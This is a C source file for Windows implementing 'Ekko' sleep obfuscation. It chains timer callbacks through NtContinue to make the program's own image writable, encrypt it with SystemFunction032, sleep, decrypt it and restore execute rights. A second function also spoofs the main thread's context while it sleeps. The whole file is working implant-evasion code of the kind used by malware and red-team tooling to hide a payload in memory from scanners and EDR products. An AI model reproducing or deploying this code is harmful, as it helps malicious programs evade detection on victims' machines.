#include <main.h>



BOOL GetFakeContext(IN PNTAPIS pNtAPIs, OUT PCONTEXT pCtx) {

	HANDLE threadsSnapshot = INVALID_HANDLE_VALUE;
	THREADENTRY32 tEntry = { 0 };
	HANDLE hThread = INVALID_HANDLE_VALUE;
	BOOL success = FALSE;

	if ((threadsSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0)) == INVALID_HANDLE_VALUE) {
		printf("[!] Failed getting thread snapshot: %d\n", GetLastError());
		goto _CLEANUP;
	}

	if (!Thread32First(threadsSnapshot, &tEntry)) {
		printf("[!] No threads\n");
		goto _CLEANUP;
	}

	do {

		if ((hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, tEntry.th32ThreadID)) == INVALID_HANDLE_VALUE) {
			printf("[!] Failed opening a thread handle: %d\n", GetLastError());
			continue;
		}

		// Try to get the context of the thread
		if (!GetThreadContext(hThread, pCtx)) {
			printf("[!] Failed getting the thread context: %d\n", GetLastError());
			continue;
		}

		success = TRUE;
		break;

	} while (Thread32Next(threadsSnapshot, &tEntry));



_CLEANUP:
	if (threadsSnapshot)
		CloseHandle(threadsSnapshot);
	if (hThread)
		CloseHandle(hThread);

	return success;
}




VOID EkkoSleep(PNTAPIS pNtAPIs, DWORD delay) {

	BYTE rnd[16] = { 0 };
	USTRING key = { 0 };
	USTRING programImage = { 0 };
	NTSTATUS status = 0x00;
	HANDLE hTimer = NULL;
	HANDLE hQueue = NULL;
	HANDLE hEvent = NULL;
	HANDLE hEventStart = NULL;
	HANDLE hEventEnd = NULL;
	CONTEXT contexts[7] = { 0 };
	CONTEXT initCtx = { 0 };
	DWORD oldProtect = 0;
	DWORD timerDelay = 0;


	printf("[+] Starting Ekko sleep\n");

	// Get the image base and size
	PVOID imageBase = GetModuleHandleA(NULL);
	ULONG imageSize = ((PIMAGE_NT_HEADERS)((PBYTE)imageBase + ((PIMAGE_DOS_HEADER)imageBase)->e_lfanew))->OptionalHeader.SizeOfImage;
	printf("[+] Program base: 0x%p, size: %ld\n", imageBase, imageSize);

	// Generate the key
	for (int i = 0; i < 16; i++) {
		rnd[i] = (BYTE)Random32();
	}

	key.Buffer = rnd;
	key.Length = key.MaximumLength = sizeof(rnd);

	programImage.Buffer = (PUCHAR)imageBase;
	programImage.Length = programImage.MaximumLength = imageSize;

	// Create a timer queue
	status = pNtAPIs->fnCreateTimerQueue(&hQueue);
	if (!NT_SUCCESS(status)) {
		printf("[!] RtlCreateTimerQueue failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	// Create events for starting the chain and the chain end
	if (!NT_SUCCESS(status = pNtAPIs->fnCreateEvent(&hEvent, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE))) {
		printf("[!] NtCreateEvent failed: 0x%08X\n", status);
		goto _CLEANUP;
	}
	if (!NT_SUCCESS(status = pNtAPIs->fnCreateEvent(&hEventStart, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE))) {
		printf("[!] NtCreateEvent failed: 0x%08X\n", status);
		goto _CLEANUP;
	}
	if (!NT_SUCCESS(status = pNtAPIs->fnCreateEvent(&hEventEnd, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE))) {
		printf("[!] NtCreateEvent failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	// Prepare the contexts

	// avoid race conditions
	if (NT_SUCCESS(status = pNtAPIs->fnCreateTimer(hQueue, &hTimer, (WAITORTIMERCALLBACKFUNC)RtlCaptureContext, &initCtx, delay += 100, 0, WT_EXECUTEINTIMERTHREAD))) {

		// wait until rtlcapturecontext is finished
		if (NT_SUCCESS(status = pNtAPIs->fnCreateTimer(hQueue, &hTimer, (WAITORTIMERCALLBACKFUNC)SetEvent, hEvent, delay += 100, 0, WT_EXECUTEINTIMERTHREAD))) {

			// wait until the context is retrieved
			if (NT_SUCCESS(status = pNtAPIs->fnWaitForSingleObject(hEvent, FALSE, FALSE))) {

				// Copy the base context
				for (int i = 0; i < 7; i++) {
					memcpy(&contexts[i], &initCtx, sizeof(CONTEXT));
					contexts[i].Rsp -= sizeof(PVOID);
					//contexts[i].Rsp -= (0x20 + sizeof(PVOID));
				}

				// Prepare the ROP chain
				// Wait for the start event to start the ROP chain
				contexts[0].Rip = (ULONG_PTR)pNtAPIs->fnWaitForSingleObject;
				contexts[0].Rcx = (ULONG_PTR)hEventStart;
				contexts[0].Rdx = (ULONG_PTR)FALSE;
				contexts[0].R8 = (ULONG_PTR)NULL;

				// Change the memory protections of the image to RW
				contexts[1].Rip = (ULONG_PTR)VirtualProtect;
				contexts[1].Rcx = (ULONG_PTR)imageBase;
				contexts[1].Rdx = (ULONG_PTR)imageSize;
				contexts[1].R8 = (ULONG_PTR)PAGE_READWRITE;
				contexts[1].R9 = (ULONG_PTR)&oldProtect;


				// Call to SystemFunction02 for encryption
				contexts[2].Rip = (ULONG_PTR)pNtAPIs->fnEncrypt;
				contexts[2].Rcx = (ULONG_PTR)&programImage;
				contexts[2].Rdx = (ULONG_PTR)&key;

				// waitforsingle object to simulate sleep
				contexts[3].Rip = (ULONG_PTR)WaitForSingleObjectEx; //(ULONG_PTR)pNtAPIs->fnWaitForSingleObject;
				contexts[3].Rcx = (ULONG_PTR)GetCurrentProcess();
				contexts[3].Rdx = (ULONG_PTR)delay;
				contexts[3].R8 = (ULONG_PTR)FALSE;

				// Call to SystemFunction02 for decryption
				contexts[4].Rip = (ULONG_PTR)pNtAPIs->fnEncrypt;
				contexts[4].Rcx = (ULONG_PTR)&programImage;
				contexts[4].Rdx = (ULONG_PTR)&key;

				// Change the memory protection to RX
				contexts[5].Rip = (ULONG_PTR)VirtualProtect;
				contexts[5].Rcx = (ULONG_PTR)imageBase;
				contexts[5].Rdx = (ULONG_PTR)imageSize;
				contexts[5].R8 = (ULONG_PTR)PAGE_EXECUTE_READ;
				contexts[5].R9 = (ULONG_PTR)&oldProtect;

				// Set the end event
				contexts[6].Rip = (ULONG_PTR)SetEvent;
				contexts[6].Rcx = (ULONG_PTR)hEventEnd;

				printf("[+] Queueing obfuscation chain\n");

				// execute timers
				for (int i = 0; i < 7; i++) {
					if (!NT_SUCCESS(status = pNtAPIs->fnCreateTimer(hQueue, &hTimer,
						(WAITORTIMERCALLBACKFUNC)pNtAPIs->fnNtContinue, &contexts[i], timerDelay += 100, 0, WT_EXECUTEINTIMERTHREAD)))
					{
						printf("[!] RtlCreateTimer failed: 0x%08X\n", status);
						goto _CLEANUP;
					}
				}

				printf("[+] Triggering the sleep obfuscation\n\n");
				if (!NT_SUCCESS(status = pNtAPIs->fnSignalAndWaitForSingleObject(hEventStart, hEventEnd, FALSE, NULL))) {
					printf("[!] NtSignalAndWaitForSingleObject failed: 0x%08X\n", status);
					goto _CLEANUP;
				}

			}
			else {
				printf("[!] Failed waiting for RtlCaptureContext: 0x%08X\n", status);
				goto _CLEANUP;
			}
		}
		else {
			printf("[!] RtlCreateTimer [SetEvent] failed: 0x%08X\n", status);
			goto _CLEANUP;
		}
	}
	else {
		printf("[!] RtlCreateTimer [RtlCaptureContext] failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

_CLEANUP:
	if (hQueue) {
		pNtAPIs->fnDeleteTimerQueue(hQueue);
		hQueue = NULL;
	}
	if (hEvent) {
		CloseHandle(hEvent);
		hEvent = NULL;
	}
	if (hEventStart) {
		CloseHandle(hEventStart);
		hEventStart = NULL;
	}
	if (hEventEnd) {
		CloseHandle(hEventEnd);
		hEventEnd = NULL;
	}
}



VOID EkkoSleepWithStackSpoof(PNTAPIS pNtAPIs, DWORD delay) {

	BYTE rnd[16] = { 0 };
	USTRING key = { 0 };
	USTRING programImage = { 0 };
	NTSTATUS status = 0x00;
	HANDLE hTimer = NULL;
	HANDLE hQueue = NULL;
	HANDLE hEvent = NULL;
	HANDLE hEventStart = NULL;
	HANDLE hEventEnd = NULL;
	HANDLE hThread = NULL;
	CONTEXT contexts[10] = { 0 };
	CONTEXT initCtx = { 0 };
	CONTEXT backupCtx = { 0 };
	CONTEXT spoofCtx = { 0 };
	DWORD oldProtect = 0;
	DWORD timerDelay = 0;


	printf("[+] Starting Ekko sleep\n");

	// Get the image base and size
	PVOID imageBase = GetModuleHandleA(NULL);
	ULONG imageSize = ((PIMAGE_NT_HEADERS)((PBYTE)imageBase + ((PIMAGE_DOS_HEADER)imageBase)->e_lfanew))->OptionalHeader.SizeOfImage;
	printf("[+] Program base: 0x%p, size: %ld\n", imageBase, imageSize);

	// Generate the key
	for (int i = 0; i < 16; i++) {
		rnd[i] = (BYTE)Random32();
	}

	key.Buffer = rnd;
	key.Length = key.MaximumLength = sizeof(rnd);

	programImage.Buffer = (PUCHAR)imageBase;
	programImage.Length = programImage.MaximumLength = imageSize;

	// Create a timer queue
	status = pNtAPIs->fnCreateTimerQueue(&hQueue);
	if (!NT_SUCCESS(status)) {
		printf("[!] RtlCreateTimerQueue failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	// Create events for starting the chain and the chain end
	if (!NT_SUCCESS(status = pNtAPIs->fnCreateEvent(&hEvent, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE))) {
		printf("[!] NtCreateEvent failed: 0x%08X\n", status);
		goto _CLEANUP;
	}
	if (!NT_SUCCESS(status = pNtAPIs->fnCreateEvent(&hEventStart, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE))) {
		printf("[!] NtCreateEvent failed: 0x%08X\n", status);
		goto _CLEANUP;
	}
	if (!NT_SUCCESS(status = pNtAPIs->fnCreateEvent(&hEventEnd, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE))) {
		printf("[!] NtCreateEvent failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	// Get a random thread context from the current proc
	spoofCtx.ContextFlags = backupCtx.ContextFlags = CONTEXT_ALL;
	if (!GetFakeContext(pNtAPIs, &spoofCtx)) {
		printf("[!] Failed to get fake context for spoofing.\n");
		goto _CLEANUP;
	}

	// Duplicate the handle for the timer thread
	if (!DuplicateHandle(GetCurrentProcess(), GetCurrentThread(), GetCurrentProcess(), &hThread, THREAD_ALL_ACCESS, FALSE, 0)) {
		printf("[!] DuplicateHandle failed: %d\n", GetLastError());
		goto _CLEANUP;
	}

	// Prepare the contexts
	// avoid race conditions
	if (NT_SUCCESS(status = pNtAPIs->fnCreateTimer(hQueue, &hTimer, (WAITORTIMERCALLBACKFUNC)RtlCaptureContext, &initCtx, delay += 100, 0, WT_EXECUTEINTIMERTHREAD))) {

		// wait until rtlcapturecontext is finished
		if (NT_SUCCESS(status = pNtAPIs->fnCreateTimer(hQueue, &hTimer, (WAITORTIMERCALLBACKFUNC)SetEvent, hEvent, delay += 100, 0, WT_EXECUTEINTIMERTHREAD))) {

			// wait until the context is retrieved
			if (NT_SUCCESS(status = pNtAPIs->fnWaitForSingleObject(hEvent, FALSE, FALSE))) {

				// Copy the base context
				for (int i = 0; i < ARRAYSIZE(contexts); i++) {
					memcpy(&contexts[i], &initCtx, sizeof(CONTEXT));
					contexts[i].Rsp -= sizeof(PVOID);
				}

				// Prepare the ROP chain
				// Wait for the start event to start the ROP chain
				contexts[0].Rip = (ULONG_PTR)pNtAPIs->fnWaitForSingleObject;
				contexts[0].Rcx = (ULONG_PTR)hEventStart;
				contexts[0].Rdx = (ULONG_PTR)FALSE;
				contexts[0].R8 = (ULONG_PTR)NULL;

				// Change the memory protections of the image to RW
				contexts[1].Rip = (ULONG_PTR)VirtualProtect;
				contexts[1].Rcx = (ULONG_PTR)imageBase;
				contexts[1].Rdx = (ULONG_PTR)imageSize;
				contexts[1].R8 = (ULONG_PTR)PAGE_READWRITE;
				contexts[1].R9 = (ULONG_PTR)&oldProtect;


				// Call to SystemFunction02 for encryption
				contexts[2].Rip = (ULONG_PTR)pNtAPIs->fnEncrypt;
				contexts[2].Rcx = (ULONG_PTR)&programImage;
				contexts[2].Rdx = (ULONG_PTR)&key;

				// Call to GetThreadContext to backup the existing context
				contexts[3].Rip = (ULONG_PTR)GetThreadContext;
				contexts[3].Rcx = (ULONG_PTR)hThread;
				contexts[3].Rdx = (ULONG_PTR)&backupCtx;

				// Call to SetThreadContext with the spoofed context
				contexts[4].Rip = (ULONG_PTR)SetThreadContext;
				contexts[4].Rcx = (ULONG_PTR)hThread;
				contexts[4].Rdx = (ULONG_PTR)&spoofCtx;


				// waitforsingle object to simulate sleep
				contexts[5].Rip = (ULONG_PTR)WaitForSingleObjectEx; //(ULONG_PTR)pNtAPIs->fnWaitForSingleObject;
				contexts[5].Rcx = (ULONG_PTR)GetCurrentProcess();
				contexts[5].Rdx = (ULONG_PTR)delay;
				contexts[5].R8 = (ULONG_PTR)FALSE;

				// Restore the context of the main thread
				contexts[6].Rip = (ULONG_PTR)SetThreadContext;
				contexts[6].Rcx = (ULONG_PTR)hThread;
				contexts[6].Rdx = (ULONG_PTR)&backupCtx;

				// Call to SystemFunction02 for decryption
				contexts[7].Rip = (ULONG_PTR)pNtAPIs->fnEncrypt;
				contexts[7].Rcx = (ULONG_PTR)&programImage;
				contexts[7].Rdx = (ULONG_PTR)&key;

				// Change the memory protection to RX
				contexts[8].Rip = (ULONG_PTR)VirtualProtect;
				contexts[8].Rcx = (ULONG_PTR)imageBase;
				contexts[8].Rdx = (ULONG_PTR)imageSize;
				contexts[8].R8 = (ULONG_PTR)PAGE_EXECUTE_READ;
				contexts[8].R9 = (ULONG_PTR)&oldProtect;

				// Set the end event
				contexts[9].Rip = (ULONG_PTR)SetEvent;
				contexts[9].Rcx = (ULONG_PTR)hEventEnd;

				printf("[+] Queueing obfuscation chain\n");

				// execute timers
				for (int i = 0; i < ARRAYSIZE(contexts); i++) {
					if (!NT_SUCCESS(status = pNtAPIs->fnCreateTimer(hQueue, &hTimer,
						(WAITORTIMERCALLBACKFUNC)pNtAPIs->fnNtContinue, &contexts[i], timerDelay += 100, 0, WT_EXECUTEINTIMERTHREAD)))
					{
						printf("[!] RtlCreateTimer failed: 0x%08X\n", status);
						goto _CLEANUP;
					}
				}

				printf("[+] Triggering the sleep obfuscation\n\n");
				if (!NT_SUCCESS(status = pNtAPIs->fnSignalAndWaitForSingleObject(hEventStart, hEventEnd, FALSE, NULL))) {
					printf("[!] NtSignalAndWaitForSingleObject failed: 0x%08X\n", status);
					goto _CLEANUP;
				}

			}
			else {
				printf("[!] Failed waiting for RtlCaptureContext: 0x%08X\n", status);
				goto _CLEANUP;
			}
		}
		else {
			printf("[!] RtlCreateTimer [SetEvent] failed: 0x%08X\n", status);
			goto _CLEANUP;
		}
	}
	else {
		printf("[!] RtlCreateTimer [RtlCaptureContext] failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

_CLEANUP:
	if (hQueue) {
		pNtAPIs->fnDeleteTimerQueue(hQueue);
		hQueue = NULL;
	}
	if (hEvent) {
		CloseHandle(hEvent);
		hEvent = NULL;
	}
	if (hEventStart) {
		CloseHandle(hEventStart);
		hEventStart = NULL;
	}
	if (hEventEnd) {
		CloseHandle(hEventEnd);
		hEventEnd = NULL;
	}
}